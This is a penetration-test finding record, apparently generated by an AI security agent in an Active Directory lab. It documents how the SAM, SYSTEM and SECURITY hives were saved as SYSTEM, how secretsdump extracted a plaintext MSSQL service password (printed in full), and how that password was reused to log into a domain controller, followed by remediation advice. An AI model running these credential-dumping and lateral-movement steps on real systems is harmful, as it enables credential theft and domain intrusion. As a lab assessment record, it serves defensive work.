# Tool Call Report: cybersecurity-risk

## Basic Info

- **Tool**: cybersecurity-risk
- **Call ID**: 3N6N07gRwU17BMVbEi8gsNXVz03
- **Identifier**: risk_lsa_mssql_password

## Parameters

### Parsed Parameters (YAML)

``````````yaml
evidence: secretsdump.py -sam sam.hive -system system.hive -security security.hive LOCAL 输出：[*] _SC_MSSQL$SQLEXPRESS / (Unknown User):YouWillNotKerboroast1ngMeeeeee；随后 NORTH\sql_svc:YouWillNotKerboroast1ngMeeeeee 对 DC02 192.168.56.11 的 SMB 登录与 LDAP bind 均成功。
parameter: HKLM\SECURITY LSA Secret _SC_MSSQL$SQLEXPRESS
payload: reg save HKLM\SECURITY security.hive /y (以 SYSTEM 身份) + secretsdump 离线解析
reproduction: 1) SRV02 上以 SYSTEM 执行 reg save HKLM\SAM|SYSTEM|SECURITY 到 C:\shares\all；2) 经 SMB guest 取回 hive；3) secretsdump.py LOCAL 解析得到 LSA 密钥 _SC_MSSQL$SQLEXPRESS 明文口令；4) 用该口令以 NORTH\sql_svc 对 DC02 做 SMB/LDAP 认证均成功。
runtime_id: ccc166f6-9330-4867-993e-9ea64b33c2e7
severity: high
solution: MSSQL 服务改用组托管服务账户（gMSA）或虚拟账户，避免 LSA 中以可逆方式存储服务口令；定期轮换服务账户口令；限制本地管理员权限与 SeDebug/SeBackup 权限，启用 Credential Guard。
summary: SRV02 CASTELBLACK 的 LSA 密钥以可解密形式保存 MSSQL 服务账户口令（_SC_MSSQL$SQLEXPRESS = YouWillNotKerboroast1ngMeeeeee），任何取得本机 SYSTEM 权限的攻击者可直接读取并用于域内认证（已实测 NORTH\sql_svc 登录 DC02 成功），构成从单机提权到域内横向的直接凭据泄露。
target: 192.168.56.22
title: MSSQL 服务账户口令以明文存于 LSA 密钥 / Plaintext Service Account Password in LSA Secrets
type: info-exposure
``````````

## Execution Result Preview

``````````
RESULT:
{
  "operation": "save_risk",
  "operation_status": "completed",
  "risk_hash": "91cfb9dc6fb92d86716079b71929f8f3"
}

OBSERVATIONS:
[risk][HIGH] Plaintext Service Account Password in LSA Secrets | Type: info-exposure


ARTIFACT:
- combined: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/combined_output.txt
- result: /home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/result.json
``````````

## Artifact Files

- [Combined output](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/combined_output.txt)
- [Stdout](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/stdout.txt)
- [Stderr](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/stderr.txt)
- [Result](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/result.json)
- [Manifest](/home/djx/Agent/graduation project/result/yakit-home/goad-eghtp/run-20261206-205155-pid1514878/aispace/1_session_20261206_641d6/task_plan-taskef6a0094-d205-4405-a6fc-e296a27777fc_初始凭证获取/tool_calls/27_cybersecurity-risk_risk_lsa_mssql_password/manifest.json)
